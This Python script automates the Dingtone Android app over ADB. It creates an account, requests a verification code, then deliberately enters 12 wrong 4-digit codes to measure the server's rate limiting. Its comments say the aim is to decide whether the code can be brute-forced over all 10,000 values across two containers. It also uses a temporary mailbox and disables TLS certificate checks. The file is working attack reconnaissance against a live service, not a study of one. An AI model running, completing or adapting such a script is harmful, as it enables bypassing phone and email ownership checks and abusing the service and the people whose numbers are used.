#!/usr/bin/env python3
# drive65.py — ★测「验证码页允许错几次」：决定 4 位码能否穷举
#   流程：建号 → 绑邮箱 → 真发码 → 故意连续输错 12 个码 → 记录每次服务端反应
import subprocess, re, time, os, ssl, json
import urllib.request
import xml.etree.ElementTree as ET

SERIAL = os.environ.get("SERIAL", "127.0.0.1:5555")
ADB = ["adb", "-s", SERIAL]
SHOTS = "/tmp/shots"
os.makedirs(SHOTS, exist_ok=True)
PKG = "me.dingtone.app.im"
PHONE = os.environ.get("PHONE", "7019976600")
MAIL_ADDR = os.environ.get("MG_ADDR", "")
MAIL_PW = os.environ.get("MG_PW", "")
TRIALS = int(os.environ.get("TRIALS", "12"))

CTX = ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
UA = {"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36"}

def sh(a, t=30):
    try:
        r = subprocess.run(ADB + a, capture_output=True, text=True, timeout=t)
        return (r.stdout or "") + (r.stderr or "")
    except Exception:
        return ""

def dump(tag):
    x = ""
    for _ in range(4):
        sh(["shell", "uiautomator dump /sdcard/u.xml"], 45)
        x = sh(["shell", "cat /sdcard/u.xml"], 25)
        if "<" in x and "node" in x:
            break
        time.sleep(2)
    if "<" in x and "</hierarchy>" not in x:
        x = ""
    if "<" in x:
        open(os.path.join(SHOTS, f"u_{tag}.xml"), "w").write(x)
    return x

def parse(xml):
    out = []
    if "<" not in xml:
        return out
    try:
        root = ET.fromstring(xml[xml.index("<"):])
    except Exception:
        return out
    for n in root.iter("node"):
        b = n.get("bounds") or ""
        m = re.match(r"\[(-?\d+),(-?\d+)\]\[(-?\d+),(-?\d+)\]", b)
        if not m:
            continue
        x1, y1, x2, y2 = map(int, m.groups())
        if x2 <= x1 or y2 <= y1:
            continue
        out.append(dict(text=(n.get("text") or "").strip(), rid=(n.get("resource-id") or ""),
                        cls=(n.get("class") or "").split(".")[-1], cx=(x1 + x2)//2, cy=(y1 + y2)//2))
    return out

def tap(x, y): sh(["shell", f"input tap {x} {y}"], 25)
def typ(s): sh(["shell", f"input text {s}"], 25)

def find(ns, rid_sub=None, text_sub=None, cls=None):
    for n in ns:
        if rid_sub and rid_sub not in n["rid"]: continue
        if text_sub is not None and text_sub.lower() not in n["text"].lower(): continue
        if cls and n["cls"] != cls: continue
        return n
    return None

LOG = open("/tmp/drive_log.txt", "w")
def say(s):
    print(s); LOG.write(s + "\n"); LOG.flush()

def show(tag):
    ns = parse(dump(tag))
    say(f"[{tag}] " + " | ".join([x["text"] for x in ns if x["text"]])[:320])
    return ns

def clear_perm(rounds=4, tag="perm"):
    for i in range(rounds):
        ns = parse(dump(f"{tag}{i}"))
        low = " ".join([x["text"] for x in ns if x["text"]]).lower()
        sk = find(ns, rid_sub="btn_skip")
        if sk and ("permission" in low or "phone access" in low):
            tap(sk["cx"], sk["cy"]); time.sleep(7); continue
        al = find(ns, text_sub="while using the app") or find(ns, text_sub="allow")
        if al and "allow" in al["text"].lower():
            tap(al["cx"], al["cy"]); time.sleep(5); continue
        return ns
    return parse(dump(tag + "end"))

def mail_latest(subject_kw="Dingtone", timeout_s=180):
    """轮询邮箱拿最新一封（只要 createdAt 最新的）"""
    if not MAIL_ADDR or not MAIL_PW:
        return None, "no-cred"
    base = "https://euploading.com"
    # 尝试常见 API（euploading 基于 mail.tm 系 API）
    for api, login_path, msg_path in [
        ("https://api.mail.tm", "/token", "/messages"),
    ]:
        try:
            body = json.dumps({"address": MAIL_ADDR, "password": MAIL_PW}).encode()
            req = urllib.request.Request(api + login_path, data=body,
                                        headers={**UA, "Content-Type":"application/json"})
            with urllib.request.urlopen(req, context=CTX, timeout=20) as r:
                tok = json.loads(r.read())["token"]
            start = time.time()
            while time.time() - start < timeout_s:
                req2 = urllib.request.Request(api + msg_path,
                        headers={**UA, "Authorization": "Bearer " + tok})
                with urllib.request.urlopen(req2, context=CTX, timeout=20) as r:
                    msgs = json.loads(r.read()).get("hydra:member", [])
                if msgs:
                    msgs.sort(key=lambda m: m.get("createdAt",""), reverse=True)
                    m0 = msgs[0]
                    req3 = urllib.request.Request(api + f"/messages/{m0['id']}",
                            headers={**UA, "Authorization": "Bearer " + tok})
                    with urllib.request.urlopen(req3, context=CTX, timeout=20) as r:
                        full = json.loads(r.read())
                    txt = (full.get("text") or "") + " " + (full.get("subject") or "")
                    mm = re.search(r"\b(\d{4,6})\b", txt)
                    if mm and (subject_kw.lower() in txt.lower() or True):
                        return mm.group(1), txt[:200]
                time.sleep(8)
        except Exception as e:
            return None, f"{type(e).__name__}:{str(e)[:60]}"
    return None, "unknown"

# ---------- 建号 ----------
sh(["shell", f"pm clear {PKG}"], 40)
sh(["shell", f"am start -n {PKG}/.activity.SplashActivity"], 30)
time.sleep(17)
for rnd in range(3):
    ns = parse(dump(f"pv{rnd}"))
    blob = " ".join([x["text"] for x in ns if x["text"]]).lower()
    if not ("privacy" in blob and "agree" in blob):
        break
    cb = find(ns, rid_sub="fl_cb_rule_service"); ag = find(ns, rid_sub="btn_agree")
    if cb: tap(cb["cx"], cb["cy"]); time.sleep(1); tap(cb["cx"], cb["cy"])
    if ag: tap(ag["cx"], ag["cy"])
    time.sleep(6)

for rnd in range(6):
    sh(["shell", f"am start -n {PKG}/.activity.WelcomeActivity"], 30)
    time.sleep(8)
    ns = parse(dump(f"w{rnd}"))
    low = " ".join([x["text"] for x in ns if x["text"]]).lower()
    sk = find(ns, rid_sub="btn_skip")
    if sk:
        tap(sk["cx"], sk["cy"]); time.sleep(8)
        ns = parse(dump(f"w{rnd}b"))
        low = " ".join([x["text"] for x in ns if x["text"]]).lower()
    if "sign up" in low:
        break

ns = parse(dump("signup"))
ed = find(ns, rid_sub="signup_login_phone_number_area")
if ed:
    tap(ed["cx"], ed["cy"]); time.sleep(1)
    for _ in range(12):
        sh(["shell", "input keyevent 67"], 8)
    typ(PHONE); time.sleep(2)
    ns = parse(dump("filled"))
cont = find(ns, rid_sub="signup_login_continue") or find(ns, text_sub="continue")
if cont: tap(cont["cx"], cont["cy"]); time.sleep(9)
ns = parse(dump("confirm"))
ok = find(ns, rid_sub="button1") or find(ns, text_sub="ok")
if ok: tap(ok["cx"], ok["cy"])

for i in range(15):
    time.sleep(10)
    ns = parse(dump(f"poll{i}"))
    act = find(ns, text_sub="activate now")
    if act:
        tap(act["cx"], act["cy"]); time.sleep(16)
        break
    if find(ns, text_sub="failed to send"):
        okb = find(ns, rid_sub="button2") or find(ns, text_sub="ok")
        if okb: tap(okb["cx"], okb["cy"])
        continue

ns = parse(dump("after_act"))
det = find(ns, text_sub="continue")
if det:
    tap(det["cx"], det["cy"]); time.sleep(12)
    ns = parse(dump("after_details"))
ets = [x for x in ns if x["cls"] == "EditText"]
if ets:
    tap(ets[0]["cx"], ets[0]["cy"]); time.sleep(1)
    typ("Jordan"); time.sleep(1)
    b = find(ns, text_sub="continue") or find(ns, text_sub="done")
    if b: tap(b["cx"], b["cy"]); time.sleep(12)

clear_perm(5, "perm")
sh(["shell", f"am start -n {PKG}/.activity.MainDingtone"], 30)
time.sleep(16)
clear_perm(3, "perm2")
say("=== 账号已建 ===")

# ---------- 注册流程已发码，直接到码页 ----------
say("=== 已点 OK 发码，当前应在验证码页 ===")
ns = parse(dump("codepage0"))
t0 = " ".join([x["text"] for x in ns if x["text"]])
say("  页面: " + t0[:300])
ets = [x for x in ns if x["cls"] == "EditText"]
say(f"  EditText {len(ets)} 个")
if not ets:
    say("  ✗ 不在码页（可能发码失败/弹窗未处理），后续按盲试继续")

KEYPAD = {"0":"code_keypad_zero","1":"code_keypad_one","2":"code_keypad_two","3":"code_keypad_three",
          "4":"code_keypad_four","5":"code_keypad_five","6":"code_keypad_six","7":"code_keypad_seven",
          "8":"code_keypad_eight","9":"code_keypad_nine"}

def enter_code(code):
    ns2 = parse(dump("pre"))
    for d in code:
        kb = find(ns2, rid_sub=KEYPAD[d])
        if kb:
            tap(kb["cx"], kb["cy"]); time.sleep(0.25)
    ns2 = parse(dump("cv"))
    btn = find(ns2, rid_sub="continue") or find(ns2, text_sub="continue")
    if btn:
        tap(btn["cx"], btn["cy"])
    else:
        tap(628, 98)
    time.sleep(6)
    ns3 = parse(dump("post"))
    return " ".join([x["text"] for x in ns3 if x["text"]])

say("=== ★连续错误码测试（关键）===")
wrong_codes = ["0000","1111","2222","3333","4444","5555","6666","7777","8888","9999","1234","4321"]
results = []
for idx, c in enumerate(wrong_codes[:TRIALS]):
    # 每次清空输入（点 delete 若干次）
    ns_c = parse(dump("clr"))
    dk = find(ns_c, rid_sub="code_keypad_delete")
    if dk:
        for _ in range(5):
            tap(dk["cx"], dk["cy"]); time.sleep(0.15)
    r = enter_code(c)
    low = r.lower()
    # 判定
    if "wrong" in low or "invalid" in low or "incorrect" in low:
        verdict = "✗错误码(服务端拒)"
    elif "too many" in low or "try again later" in low or "more than" in low or "locked" in low:
        verdict = "🔒被限流/锁定"
    elif "linked" in low or "success" in low:
        verdict = "★奇迹：蒙对了"
    else:
        verdict = "？未知"
    results.append((c, verdict, r[:150]))
    say(f"  第{idx+1}次 {c}: {verdict}  | 页面: {r[:140]}")
    if "限流" in verdict or "锁定" in verdict or "奇迹" in verdict:
        break

say("=== 汇总 ===")
say(f"  试了 {len(results)} 次")
for c, v, t in results:
    say(f"    {c} → {v}")
survived = sum(1 for _,v,_ in results if "错误码" in v)
say(f"  成功提交并被判错 {survived} 次 / 共 {len(results)} 次")
say("  ★判读：若 survived>=8 且无锁定 ⇒ 4位码可穷举（10000次，可两容器分摊）")
LOG.close()